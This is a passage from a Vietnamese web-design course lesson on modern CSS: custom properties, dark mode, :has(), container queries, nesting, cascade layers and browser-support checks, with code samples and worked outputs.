getComputedStyle(document.documentElement).getPropertyValue('--brand');
<span class="tok-comment">// đọc lại giá trị: '#c62828' (có thể kèm khoảng trắng đầu)</span></code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Khai báo</span><span class="lz-d"><code>--brand: #0b57d0</code> đặt ở <code>:root</code> (hoặc ở bất kỳ phần tử nào).</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kế thừa xuống cây</span><span class="lz-d">Mọi phần tử con thừa hưởng giá trị, trừ khi bị khai báo lại ở giữa đường.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">var() thay vào</span><span class="lz-d">Mỗi <code>var(--brand)</code> được thay bằng giá trị đã tính của biến <em>tại phần tử đó</em>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Vẽ ra màn hình</span><span class="lz-d">Đổi biến lúc chạy (DevTools hay JavaScript) thì trang tự tính lại và vẽ lại.</span></div>
</div>
<p>Để thấy rõ "kế thừa", "dự phòng", "biến trỏ biến" và cả một cái bẫy, mình viết một mô hình nhỏ bằng Node: một cây phần tử, mỗi nút có biến riêng, hàm đi từ nút lên cha để tìm biến. Đây là mô hình để học, không phải trình duyệt thật, nhưng trường hợp "bẫy" (dòng 3–4) đã được kiểm lại trên Chrome. Tệp <code>01-bien-css.mjs</code>:</p>
<div class="out">header .btn        --brand            =&gt; #0b57d0   // nút trong header, kế thừa từ :root
header .btn        --btn-bg           =&gt; #0b57d0   // biến trỏ biến (--btn-bg → --brand)
.theme-red .btn    --btn-bg           =&gt; #0b57d0   // BẪY: --btn-bg khai báo ở :root nên đã "chốt" theo --brand của :root
.theme-red2 .btn   --btn-bg           =&gt; #c62828   // khai báo lại --btn-bg trong .theme-red2 thì mới ra màu đỏ
header .btn        --khong-co         =&gt; undefined (không có biến)   // biến chưa từng định nghĩa
header .btn        --khong-co, #999   =&gt; #999   // ví dụ var(--khong-co, #999): dùng dự-phòng
header .btn        --a                =&gt; null (vô hiệu: vòng tròn)   // vòng tròn --a → --b → --a</div>
<p>Đọc kết quả: dòng 1–2 cho thấy biến được kế thừa và "biến trỏ biến" hoạt động. Dòng 3 là điều làm nhiều người bất ngờ: <code>--btn-bg: var(--brand)</code> được khai báo ở <code>:root</code>, nên nó <strong>đã chốt thành màu xanh ngay tại <code>:root</code></strong>; đổi <code>--brand</code> sang đỏ ở khối con <code>.theme-red</code> <em>không</em> làm <code>--btn-bg</code> đổi theo. Dòng 4 là cách chữa: khai báo lại <code>--btn-bg</code> ngay trong khối con. Dòng 5–6: biến chưa định nghĩa trả về "không có" và <code>var()</code> dùng giá trị dự phòng. Dòng cuối: hai biến trỏ vòng tròn nhau thì vô hiệu.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — biến trỏ biến "chốt" giá trị ở nơi khai báo, không phải nơi dùng.</strong> Bạn đặt <code>--btn-bg: var(--brand)</code> ở <code>:root</code>, sau đó viết <code>.theme-red { --brand: red }</code> và mong mọi nút trong khối đó thành đỏ. Thực tế nút vẫn xanh, vì <code>--btn-bg</code> đã được tính xong ở <code>:root</code>. Cách tránh: khai báo lại biến phụ thuộc (<code>--btn-bg</code>) trong chính khối bạn đổi biến gốc, hoặc cho phần tử dùng thẳng <code>var(--brand)</code>. Tôi đã kiểm lại hành vi này bằng một trang HTML thật trên Chrome.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — dùng biến trong điều kiện media query.</strong> Viết <code>@media (min-width: var(--bp))</code> <strong>không chạy</strong>: biến CSS không dùng được bên trong điều kiện của <code>@media</code> hay <code>@container</code>. Hãy viết số cứng ở đó (ví dụ <code>768px</code>); biến chỉ dùng được trong <em>giá trị</em> của thuộc tính.</p></div>
<p><strong>Đặt tên token cho gọn.</strong> Nhiều đội chia hai tầng: tầng "thô" mô tả giá trị (<code>--blue-600: #0b57d0</code>) và tầng "ngữ nghĩa" mô tả vai trò (<code>--brand: var(--blue-600)</code>, <code>--text</code>, <code>--surface</code>). Giao diện chỉ dùng tầng ngữ nghĩa; khi đổi chế độ tối bạn chỉ đổi tầng ngữ nghĩa. Nhớ bẫy ở trên: nếu tầng ngữ nghĩa trỏ sang tầng thô, hãy khai báo lại tầng ngữ nghĩa trong chế độ tối.</p>
<p><strong>Nâng cao (đọc cho biết):</strong> quy tắc <code>@property</code> cho phép "đăng ký" biến với kiểu dữ liệu (ví dụ là màu) để biến có thể animate được. Đây là tính năng mới hơn; trước khi dùng hãy tra mức hỗ trợ (mục cuối bài).</p>

<h3>2. Chế độ tối: prefers-color-scheme, color-scheme và nút chọn tay</h3>
<p>Hệ điều hành (Windows, macOS, Android, iOS) có cài đặt sáng/tối. Trình duyệt cho CSS biết cài đặt đó qua <strong>media feature</strong> (đặc trưng truy vấn) tên là <code>prefers-color-scheme</code>, có hai giá trị hay dùng: <code>light</code> và <code>dark</code>. Kết hợp với biến CSS ở mục 1, "chế độ tối" chỉ còn là đổi giá trị của vài biến.</p>
<p>Có ba mảnh ghép, và bạn nên dùng đủ cả ba:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Mảnh 1</span><span class="lz-t">Hệ điều hành</span><span class="lz-d">Người dùng bật chế độ tối ở máy; <code>@media (prefers-color-scheme: dark)</code> khớp.</span></div>
<div class="lz-step"><span class="lz-k">Mảnh 2</span><span class="lz-t">Lựa chọn của người dùng</span><span class="lz-d">Nút "Sáng/Tối" trên trang đặt <code>data-theme</code> vào thẻ <code>&lt;html&gt;</code> và lưu vào <code>localStorage</code>. Lựa chọn tay thắng cài đặt hệ thống.</span></div>
<div class="lz-step"><span class="lz-k">Mảnh 3</span><span class="lz-t">color-scheme</span><span class="lz-d">Báo trình duyệt "trang hỗ trợ cả hai" để ô nhập, thanh cuộn và nền mặc định cũng đổi theo.</span></div>
</div>
<pre><code class="language-css">:root { color-scheme: light dark; --bg: #ffffff; --text: #1a1a1a; }
<span class="tok-comment">/* mặc định = sáng */</span>

@media (prefers-color-scheme: dark) {
  :root:not([data-theme="light"]) { --bg: #14161a; --text: #f2f2f2; }
  <span class="tok-comment">/* hệ điều hành đang tối, TRỪ khi người dùng đã chọn "sáng" bằng tay */</span>
}
:root[data-theme="dark"] { --bg: #14161a; --text: #f2f2f2; }
<span class="tok-comment">/* người dùng bấm nút chọn tối */</span>

body { color: var(--text); background: var(--bg); }</code></pre>
<p><code>color-scheme: light dark</code> ở <code>:root</code> (và thẻ <code>&lt;meta name="color-scheme" content="light dark"&gt;</code> trong <code>&lt;head&gt;</code>) làm các thành phần mặc định của trình duyệt — ô nhập, thanh cuộn, nền trang khi bạn chưa đặt — chuyển theo chế độ. Thiếu dòng này, bạn sẽ thấy nền tối nhưng ô nhập vẫn trắng chói.</p>
<p>Để tránh "nháy" (trang hiện sáng một khoảnh khắc rồi mới chuyển tối), đoạn script đọc lựa chọn đã lưu phải chạy <strong>trong <code>&lt;head&gt;</code>, trước khi trang vẽ lần đầu</strong>. Đây là một trong số ít trường hợp chấp nhận script chặn parser, vì nó cực ngắn (nhớ lại chuyện script chặn render ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">bài A.2</a>):</p>
<pre><code class="language-html">&lt;meta name="color-scheme" content="light dark"&gt;
&lt;script&gt;
  <span class="tok-comment">// chạy trong &lt;head&gt;, trước khi trang vẽ: đặt theme đã lưu</span>
  var saved = localStorage.getItem('theme');
  if (saved === 'light' || saved === 'dark') document.documentElement.dataset.theme = saved;
&lt;/script&gt;</code></pre>
<div class="callout ok"><strong>Cách mới gọn hơn:</strong> hàm CSS <code>light-dark(màu-sáng, màu-tối)</code> cho phép viết cả hai màu trong một khai báo, đỡ phải lặp khối <code>@media</code> và <code>[data-theme]</code> như trên. Nó cần <code>color-scheme</code> và còn khá mới, nên trước khi dùng hãy tra caniuse/MDN (mục cuối bài) và chạy thử trang <code>06-supports.html</code> để biết trình duyệt của bạn nói gì.</div>
<p><strong>Chế độ tối không phải "đảo màu".</strong> Nền đen với chữ trắng chưa đủ: mỗi cặp chữ/nền phải đủ <strong>tương phản</strong> (contrast). Chuẩn WCAG (bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">1.8</a>) yêu cầu tối thiểu 4,5:1 cho chữ thường ở mức AA, 3:1 cho chữ lớn và thành phần giao diện như viền, icon. Mình tính bằng công thức chính thức của WCAG cho các cặp màu trong <code>01-theme.css</code> (tệp <code>06-contrast.mjs</code>):</p>
<div class="out">== chế độ SÁNG
text trên bg                  17.40:1  cần &gt;= 4.5  ĐẠT
muted trên surface             5.48:1  cần &gt;= 4.5  ĐẠT
chữ nút trên brand             6.39:1  cần &gt;= 4.5  ĐẠT
brand trên bg (viền/icon)      6.39:1  cần &gt;= 3  ĐẠT
== chế độ TỐI
text trên bg                  16.18:1  cần &gt;= 4.5  ĐẠT
muted trên surface             7.30:1  cần &gt;= 4.5  ĐẠT
chữ nút trên brand             8.88:1  cần &gt;= 4.5  ĐẠT
brand trên bg (viền/icon)      8.59:1  cần &gt;= 3  ĐẠT
== ví dụ xấu: chữ #6b6b6b trên nền #14161a  =&gt;  3.40:1</div>
<p>Cả hai chế độ đều đạt. Dòng cuối là ví dụ xấu hay gặp: đổi nền sang gần đen nhưng quên đổi chữ phụ, nên chữ xám <code>#6b6b6b</code> chỉ còn 3,40:1 — trượt ngưỡng 4,5:1 cho chữ thường. Lưu ý: ở chế độ tối, màu thương hiệu thường phải <strong>sáng hơn</strong> bản chế độ sáng (xanh <code>#0b57d0</code> trên nền tối sẽ tối quá), đó là lý do <code>--brand</code> có hai giá trị.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — chỉ đổi nền và chữ chính.</strong> Bạn đổi <code>--bg</code> và <code>--text</code> rồi xem như xong, nhưng quên chữ phụ, viền, bóng đổ, ảnh logo nền trắng và màu liên kết. Kết quả: vài chỗ chữ mờ gần như biến mất. Cách tránh: dùng cùng bộ biến cho mọi chỗ (không viết màu cứng), rồi chạy kiểm tra tương phản từng cặp và bật DevTools → Rendering → "Emulate CSS media feature prefers-color-scheme" để xem cả trang ở chế độ tối.</p></div>

<h3>3. :has() — chọn phần tử cha theo con</h3>
<p>Từ trước đến nay selector chỉ "đi từ ngoài vào trong": <code>.card img</code> chọn ảnh nằm trong thẻ. Không có cách nào nói "chọn <em>cái thẻ</em> nào có ảnh bên trong". <code>:has()</code> (đọc là "có chứa") lấp chỗ trống đó. Nó còn được gọi là <strong>relational pseudo-class</strong> (lớp giả quan hệ) vì kiểm tra quan hệ của phần tử với những phần tử khác.</p>
<pre><code class="language-css">.card:has(img)            { display: grid; grid-template-columns: 96px 1fr; }
<span class="tok-comment">/* thẻ CÓ ẢNH bên trong thì chia hai cột */</span>
.opt:has(input:checked)   { background: var(--brand); color: var(--on-brand); }
<span class="tok-comment">/* nhãn chứa checkbox đã tick thì nổi bật */</span>
.field:has(input:not(:placeholder-shown):invalid) { color: #c62828; }
<span class="tok-comment">/* ô đã gõ mà sai thì cả nhóm đỏ */</span>
:root:has(#toi:checked)   { --bg: #14161a; --text: #f2f2f2; }
<span class="tok-comment">/* công tắc tối KHÔNG cần JavaScript */</span>
h2:has(+ p)               { margin-bottom: 0; }
<span class="tok-comment">/* h2 đứng liền trước một p */</span></code></pre>
<p>Quy tắc đọc: phần <strong>trước</strong> <code>:has()</code> là thứ được chọn; phần <strong>trong ngoặc</strong> là điều kiện. Vậy <code>.card:has(img)</code> chọn <code>.card</code> (không phải <code>img</code>). Bên trong ngoặc được phép dùng ký hiệu quan hệ: <code>:has(&gt; img)</code> chỉ con trực tiếp, <code>:has(+ p)</code> là anh em liền sau. Ghi nhớ bốn ứng dụng hay gặp:</p>
<ul>
<li><strong>Thành phần thích nghi theo nội dung</strong>: thẻ có ảnh/không có ảnh, danh sách có nhiều mục.</li>
<li><strong>Biểu mẫu</strong>: tô đỏ cả nhóm khi ô bên trong không hợp lệ (xem lại ràng buộc HTML5 ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-9-validate-form">bài 3.9</a>); làm nổi nhãn khi checkbox được tick.</li>
<li><strong>Công tắc không JavaScript</strong>: <code>:root:has(#toi:checked)</code> đổi biến khi checkbox được tick — trang <code>02-has.html</code> làm đúng như vậy.</li>
<li><strong>Trạng thái toàn trang</strong>: <code>body:has(.modal.open)</code> để khoá cuộn khi hộp thoại mở (đừng lạm dụng).</li>
</ul>
<p>Bảng dưới có ba selector phụ, nên làm quen trước. <code>:is(a, b)</code> nghĩa là "khớp nếu <em>một trong</em> các selector này khớp" (ví dụ <code>:is(h1, h2)</code> khớp cả hai loại tiêu đề). <code>:where()</code> giống hệt <code>:is()</code> nhưng specificity luôn bằng 0. <code>:not(x)</code> nghĩa là "<em>không</em> khớp x".</p>
<p><strong>Specificity của <code>:has()</code></strong>: bằng specificity của đối số mạnh nhất bên trong. Còn <code>:where()</code> luôn bằng 0, <code>:is()</code> và <code>:not()</code> cũng lấy đối số mạnh nhất. Chạy tệp <code>02-specificity.mjs</code> (mình viết một bộ tính specificity nhỏ, bạn đã học cách tính (a,b,c) ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">bài 2.6</a>):</p>
<div class="out">p                    (0,0,1)   // thẻ
.card                (0,1,0)   // một class
.card:has(img)       (0,1,1)   // :has(img) cộng đối số = một thẻ
.card:has(#hero)     (1,1,0)   // :has(#hero) mang specificity của #hero
.card:has(.a, #b)    (1,1,0)   // lấy đối số lớn nhất trong danh sách
:where(.card) p      (0,0,1)   // :where() luôn bằng 0
:is(#a, .b) p        (1,0,1)   // :is() lấy đối số lớn nhất
a:not(.x)            (0,1,1)   // :not(.x) tính như .x
li:nth-child(2)      (0,1,1)   // :nth-child tính như một pseudo-class
ul li a              (0,0,3)   // ba thẻ, vẫn thua một class</div>
<p>Đọc dòng 3 và 4: <code>.card:has(img)</code> ra (0,1,1) vì <code>.card</code> là (0,1,0) cộng với đối số <code>img</code> là (0,0,1). Còn <code>.card:has(#hero)</code> ra (1,1,0) — một <code>id</code> bên trong <code>:has()</code> làm cả selector nặng lên. Dòng 6: <code>:where(.card) p</code> chỉ còn (0,0,1) — rất yếu, dễ bị ghi đè, nên các bộ reset hay dùng nó.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng <code>.card:has(img)</code> chọn cái ảnh.</strong> Nó chọn <code>.card</code>. Nếu bạn muốn tô viền cho ảnh, viết <code>.card img</code>. Một bẫy nữa trên biểu mẫu: <code>:invalid</code> khớp ngay cả ô <code>required</code> còn trống từ lúc trang mới tải, nên trang vừa mở đã đỏ lòm. Trong demo mình dùng <code>input:not(:placeholder-shown):invalid</code> (chỉ đỏ khi đã gõ gì đó và sai); đó là cách ổn định, kèm <code>placeholder=" "</code> (một dấu cách) để selector hoạt động.</p></div>
<div class="callout warn"><strong>Giới hạn và chi phí:</strong> không đặt <code>:has()</code> trong <code>:has()</code>, và bên trong nó không dùng pseudo-element (như <code>::before</code>). Vì trình duyệt phải nhìn xuống cây con để quyết định, hãy viết <strong>hẹp</strong>: <code>.card:has(&gt; img)</code> tốt hơn <code>*:has(img)</code>. Với trang nhỏ của đồ án bạn sẽ không thấy chậm, nhưng thói quen viết hẹp là thói quen đúng.</div>

<h3>4. Container query: thẻ tự biết mình đang nằm ở đâu</h3>
<p>Ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-2-media-query">bài 4.2</a> bạn đã học <code>@media</code>: nó hỏi "cửa sổ trình duyệt rộng bao nhiêu?". Vấn đề: cùng một thẻ khoá học có thể nằm ở cột trái rộng 260px <em>và</em> ở nội dung chính rộng 800px của <em>cùng một cửa sổ</em>. Media query cho cả hai chỗ cùng một câu trả lời, nên thẻ không thể khác nhau. <strong>Container query</strong> (truy vấn khung chứa) giải quyết bằng cách hỏi "<em>khung chứa</em> của tôi rộng bao nhiêu?". Cần hai bước:</p>
<pre><code class="language-css">.slot { container-type: inline-size; container-name: slot; }
<span class="tok-comment">/* bước 1: biến .slot thành "khung chứa" để đo */</span>

.card { display: grid; gap: .5rem; }
<span class="tok-comment">/* mặc định: xếp dọc */</span>

@container slot (min-width: 420px) {
  .card { grid-template-columns: 140px 1fr; }
}
<span class="tok-comment">/* bước 2: khung chứa rộng từ 420px thì thẻ xếp ngang */</span>

.card h3 { font-size: clamp(1rem, 5cqi, 1.6rem); }
<span class="tok-comment">/* cqi = 1% bề rộng khung chứa */</span></code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đánh dấu khung chứa</span><span class="lz-d"><code>container-type: inline-size</code> (đo chiều ngang) và tuỳ chọn <code>container-name</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Viết @container</span><span class="lz-d"><code>@container tên (min-width: 420px) { … }</code> — luật bên trong áp cho <em>con cháu</em> của khung chứa.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Trình duyệt đo</span><span class="lz-d">Mỗi khi khung chứa đổi kích thước, điều kiện được tính lại và bố cục đổi theo.</span></div>
</div>
<p>Ba điều dễ nhầm:</p>
<ul>
<li><strong>Khung chứa không tự đổi chính nó.</strong> <code>@container</code> chỉ tạo kiểu cho <em>phần tử bên trong</em> khung chứa, không phải chính khung chứa. Vì vậy ta cần một lớp bọc (<code>.slot</code>) bao ngoài thẻ (<code>.card</code>).</li>
<li><strong>Đo phần nội dung (content box).</strong> Hộp rộng 420px có padding 16px mỗi bên và viền 2px mỗi bên chỉ còn 384px nội dung. Chạy <code>04-container.mjs</code>:</li>
</ul>
<div class="out">chỗ đặt thẻ             @media (viewport)   bề rộng đo  @container
sidebar (cột hẹp)       ÁP DỤNG             280px       không
main (cột rộng)         ÁP DỤNG             700px       ÁP DỤNG
modal có padding lớn    ÁP DỤNG             384px       không
(viewport = 1000px, ngưỡng = 400px)
Media query cho kết quả GIỐNG NHAU ở cả ba chỗ — nó không biết thẻ nằm đâu.
Dòng 3: hộp rộng 420px nhưng nội dung chỉ 384px nên container query KHÔNG áp dụng.</div>
<ul>
<li><strong>Đơn vị mới <code>cqi</code>/<code>cqw</code></strong>: 1cqi = 1% bề rộng (chiều inline) của khung chứa gần nhất, tiện cho chữ co giãn như <code>clamp(1rem, 5cqi, 1.6rem)</code>. Hàm <code>clamp()</code> bạn đã gặp ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">bài 4.3</a>.</li>
</ul>
<p>Vậy khi nào dùng cái nào? Quy tắc ngón tay cái: <strong>bố cục cả trang</strong> (khung header/sidebar/footer, số cột lưới chính) dùng <code>@media</code>; <strong>thành phần dùng lại ở nhiều chỗ</strong> (thẻ, widget, bảng giá) dùng <code>@container</code>.</p>
<table>
<thead><tr><th>Tiêu chí</th><th>@media</th><th>@container</th></tr></thead>
<tbody>
<tr><td>Đo cái gì</td><td>Cửa sổ (viewport) hoặc thiết bị</td><td>Khung chứa gần nhất có <code>container-type</code></td></tr>
<tr><td>Hợp với</td><td>Khung trang, dùng/không dùng chế độ tối, in ấn</td><td>Thành phần dùng lại: thẻ, widget</td></tr>
<tr><td>Cần chuẩn bị</td><td>Không</td><td>Phải đặt <code>container-type</code> trên khung chứa</td></tr>
<tr><td>Thẻ ở cột hẹp và cột rộng cùng lúc</td><td>Không phân biệt được</td><td>Mỗi thẻ tự quyết theo chỗ của nó</td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — quên <code>container-type</code>, hoặc khung chứa bị co về gần 0.</strong> Không có <code>container-type</code> thì <code>@container</code> không khớp ở đâu cả và <strong>không có thông báo lỗi nào</strong>; trang vẫn hiện, chỉ là luật không áp. Ngược lại, <code>container-type: inline-size</code> làm bề rộng của khung chứa không còn phụ thuộc vào nội dung bên trong, nên nếu khung chứa là phần tử flex hay inline mà chưa có bề rộng rõ ràng, nó có thể co lại rất hẹp. Cách tránh: cho khung chứa một bề rộng rõ (<code>width</code>, <code>flex: 1</code> kèm <code>min-width: 0</code>…) như trong <code>03-container.html</code>.</p></div>

<h3>5. CSS nesting: bỏ việc gõ lại tên cha</h3>
<p>Bạn từng viết <code>.card</code>, <code>.card h3</code>, <code>.card p</code>, <code>.card:hover</code> — lặp tên cha liên tục. Trước đây người ta dùng Sass để lồng. Nay trình duyệt hiểu thẳng <strong>nesting</strong> (lồng nhau) trong CSS thường, không cần bước build:</p>
<pre><code class="language-css">.card {
  padding: 1rem;
  h3 { margin: 0; }              <span class="tok-comment">/* = .card h3 */</span>
  &amp;:hover { border-color: blue; } <span class="tok-comment">/* = .card:hover (dính liền thì cần &amp;) */</span>
  .list &amp; { background: white; }  <span class="tok-comment">/* = .list .card (cha đứng sau) */</span>
  @media (min-width: 600px) {     <span class="tok-comment">/* at-rule lồng bên trong */</span>
    padding: 1.5rem;
  }
}</code></pre>
<p>Ký hiệu <code>&amp;</code> nghĩa là "chính selector cha". Dùng khi dính liền (<code>&amp;:hover</code>, <code>&amp;.is-hot</code>) hoặc khi cha đứng <em>sau</em> (<code>.list &amp;</code>). Luật con thường như <code>h3 { }</code> thì viết thẳng được trong trình duyệt hiện nay; vài bản trình duyệt cũ hơn (khoảng đầu giai đoạn nesting xuất hiện) đòi viết <code>&amp; h3</code>, nếu thấy luật con không chạy thì thêm <code>&amp;</code> là xong. <code>@media</code> cũng lồng được vào trong luật, nhờ vậy điều kiện nằm cạnh luật nó điều khiển. Mình đã so hai tệp <code>04-nesting.css</code> (lồng) và <code>04-phang.css</code> (phẳng) bằng Chrome: giá trị tính toán của mọi phần tử giống hệt nhau, ở cả cửa sổ rộng lẫn hẹp.</p>
<p><strong>Specificity khi lồng</strong>: <code>&amp;</code> hoạt động như <code>:is(selector cha)</code>, nên lấy specificity của <em>nhánh mạnh nhất</em> trong danh sách cha. Chạy tiếp <code>02-specificity.mjs</code>, phần nesting:</p>
<div class="out">--- nesting: &amp; = :is(selector cha)
cha ".card" + con "&amp; p" =&gt; :is(.card) p                 (0,1,1)
cha ".card" + con ".list &amp;" =&gt; .list :is(.card)             (0,2,0)
cha ".a, #b" + con "&amp; .x" =&gt; :is(.a, #b) .x               (1,1,0)
Chú ý: ".a, #b { &amp; .x }" cho (1,1,0) — nhánh ".a .x" cũng bị nâng lên (1,1,0). Khác với Sass.</div>
<p>Dòng cuối là chỗ khác với Sass: cha là <code>.a, #b</code> thì mọi nhánh con bị tính như <code>#b</code>, kể cả nhánh <code>.a .x</code>. Vì vậy hãy lồng nông (một đến hai cấp) và tránh danh sách cha trộn nhiều mức mạnh/yếu.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — viết như Sass: <code>&amp;-title</code> hay lồng quá sâu.</strong> CSS nesting <strong>không</strong> ghép chuỗi: <code>&amp;-title</code> không tạo ra <code>.card-title</code> (hành vi này của Sass không có trong CSS). Muốn có <code>.card-title</code> hãy viết thẳng <code>.card-title</code> hoặc <code>.title</code> lồng trong <code>.card</code>. Lồng 4–5 cấp cũng nâng specificity và làm mã khó đọc, như ví dụ cha <code>.a, #b</code> ở trên.</p></div>

<h3>6. Cascade layers: xếp tầng ưu tiên cho CSS của mình và của thư viện</h3>
<p>Nhắc lại <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-cascade">bài 2.3</a>: khi hai luật cùng tranh một thuộc tính, trình duyệt xét <strong>độ quan trọng (<code>!important</code>) → specificity → thứ tự viết</strong>. <strong>Cascade layers</strong> (tầng cascade) chen thêm một tầng so sánh <em>trước</em> specificity. Bạn tự khai báo thứ tự các tầng; tầng khai báo sau thắng tầng khai báo trước, <strong>bất kể specificity</strong>.</p>
<pre><code class="language-css">@layer reset, lib, mine;
<span class="tok-comment">/* khai báo THỨ TỰ ngay đầu tệp: reset yếu nhất, mine mạnh nhất */</span>

@import url("bootstrap.css") layer(lib);
<span class="tok-comment">/* cả tệp thư viện nằm trong layer lib */</span>

@layer mine {
  .btn { background: #0b57d0; }
  <span class="tok-comment">/* specificity thấp nhưng vẫn thắng .toolbar .btn.primary trong layer lib */</span>
}</code></pre>
<p>Hai luật đặc biệt cần thuộc:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Mạnh nhất (luật thường)</span><span class="lz-v">CSS <strong>không nằm trong layer nào</strong> — thắng mọi layer, kể cả khi specificity thấp hơn.</span></div>
<div class="lz-layer"><span class="lz-k">Layer khai báo sau</span><span class="lz-v">Ví dụ <code>mine</code> — thắng layer khai báo trước.</span></div>
<div class="lz-layer"><span class="lz-k">Layer khai báo trước</span><span class="lz-v">Ví dụ <code>lib</code>, rồi <code>reset</code> — yếu dần.</span></div>
<div class="lz-layer"><span class="lz-k">Với !important</span><span class="lz-v"><strong>Đảo ngược hoàn toàn</strong>: layer khai báo <em>trước</em> thắng, và CSS không layer là yếu nhất trong các khai báo <code>!important</code>.</span></div>
</div>
<p>Mình viết một mô hình Node nhỏ (<code>03-layers.mjs</code>) gồm năm tình huống; và trang <code>05-layers.html</code> thử hai kịch bản đầu trên Chrome thật (khi đó nút đỏ ở cách A, xanh ở cách B):</p>
<div class="out">thứ tự layer: reset → lib → mine  (khai báo bằng @layer reset, lib, mine;)
1) lib selector dài, mine ngắn, KHÔNG layer
   =&gt; THẮNG: (không layer) .toolbar .btn.primary
2) cùng hai luật, lib trong layer lib, mine trong layer mine
   =&gt; THẮNG: mine .btn
3) lib trong layer, CSS của mình để NGOÀI layer, specificity thấp
   =&gt; THẮNG: (không layer) button
4) cả hai !important: layer khai báo TRƯỚC thắng
   =&gt; THẮNG: lib .toolbar .btn.primary !important
5) !important của lib thắng luật thường của mine
   =&gt; THẮNG: lib .toolbar .btn.primary !important</div>
<p>Soi từng kịch bản: (1) không layer, thư viện thắng nhờ selector dài — nỗi đau cũ. (2) đưa thư viện vào layer <code>lib</code>, CSS của mình vào layer <code>mine</code> sau đó: <code>.btn</code> ngắn vẫn thắng. (3) CSS của mình để ngoài layer thì thắng luôn. (4) và (5): với <code>!important</code> thứ tự đảo ngược, và một <code>!important</code> trong layer thư viện thắng luật thường của bạn, kể cả bạn dùng <code>#id</code>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — thứ tự layer do lần xuất hiện ĐẦU TIÊN quyết định, và <code>!important</code> đảo chiều.</strong> Nếu <code>@layer mine { … }</code> xuất hiện trong tệp trước khi bạn khai báo <code>@layer reset, lib, mine;</code>, thứ tự đã chốt theo dòng đầu. Vì vậy luôn khai báo thứ tự ở <em>dòng đầu tiên</em> của CSS. Đồng thời đừng rải <code>!important</code> trong layer: nó đảo ưu tiên và làm bạn khó đoán hơn, chứ không dễ hơn.</p></div>
<p>Giá trị thực tế: các framework hiện đại đã dùng layer, ví dụ các bản Tailwind mới tổ chức CSS thành các layer để tiện ghi đè — kiểm tra tài liệu của đúng phiên bản bạn dùng. Với <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-4-bootstrap">Bootstrap (bài 4.4)</a>, bạn có thể nạp nó vào một layer thấp rồi viết CSS của mình ở layer cao hơn, khỏi phải chống nhau bằng selector dài hay <code>!important</code>. Muốn đọc thêm về tổ chức CSS: <a href="/courses/web-foundations/learn?lessonSlug=wf-12-3-css-architecture">web-foundations bài 12.3 — Đặt tên và tổ chức CSS</a>.</p>

<h3>7. Trình duyệt hỗ trợ tới đâu? Baseline, caniuse và @supports</h3>
<p>Tính năng mới chỉ có ích khi trình duyệt của <em>người dùng</em> hiểu nó. Có ba nơi tra cứu đáng tin:</p>
<ul>
<li><strong>caniuse.com</strong>: bảng "trình duyệt nào, phiên bản nào có tính năng này".</li>
<li><strong>MDN</strong>: mỗi trang tính năng có mục <strong>Browser compatibility</strong> (khả năng tương thích trình duyệt) ở cuối trang.</li>
<li><strong>Baseline</strong> (web.dev/baseline): một nhãn tóm tắt. <em>Newly available</em> (mới có sẵn) nghĩa là cả bốn trình duyệt chính — Chrome, Edge, Firefox, Safari — đều đã hỗ trợ; <em>Widely available</em> (có sẵn rộng rãi) nghĩa là đã như vậy được khoảng 30 tháng; <em>Limited availability</em> (hạn chế) nghĩa là chưa đủ cả bốn.</li>
</ul>
<table>
<thead><tr><th>Tính năng</th><th>Mức hỗ trợ (đại ý)</th><th>Dùng được cho đồ án?</th></tr></thead>
<tbody>
<tr><td>Biến CSS, <code>prefers-color-scheme</code></td><td>Từ lâu, có ở mọi trình duyệt hiện hành</td><td>Có, dùng thoải mái</td></tr>
<tr><td><code>@layer</code></td><td>Đủ cả bốn trình duyệt từ khoảng 2022</td><td>Có</td></tr>
<tr><td>Container query (kích thước)</td><td>Đủ cả bốn từ khoảng đầu 2023</td><td>Có</td></tr>
<tr><td>CSS nesting, <code>:has()</code></td><td>Đủ cả bốn từ khoảng cuối 2023</td><td>Có, nên có nhánh dự phòng nếu khách dùng máy cũ</td></tr>
<tr><td><code>light-dark()</code>, <code>@property</code></td><td>Mới hơn nữa</td><td>Tra caniuse trước khi dùng</td></tr>
<tr><td>Tính năng thử nghiệm (ví dụ <code>animation-timeline</code>)</td><td>Có thể chỉ một vài trình duyệt</td><td>Chỉ dùng như phần "thêm cho đẹp"</td></tr>
</tbody>
</table>
<p>Các mốc năm trên mình nêu để bạn có cảm giác về độ mới; con số chính xác bạn nên tra lại ở caniuse/MDN vì các trang đó luôn cập nhật. Chiến lược chuẩn gọi là <strong>progressive enhancement</strong> (cải tiến dần): viết bản chạy được ở mọi nơi trước, rồi thêm tính năng mới bên trên, bọc trong <code>@supports</code> (hỏi trình duyệt "bạn có hiểu cái này không?").</p>
<pre><code class="language-css">.card { padding: 1rem; }
<span class="tok-comment">/* bản "chạy được ở mọi nơi" viết trước */</span>
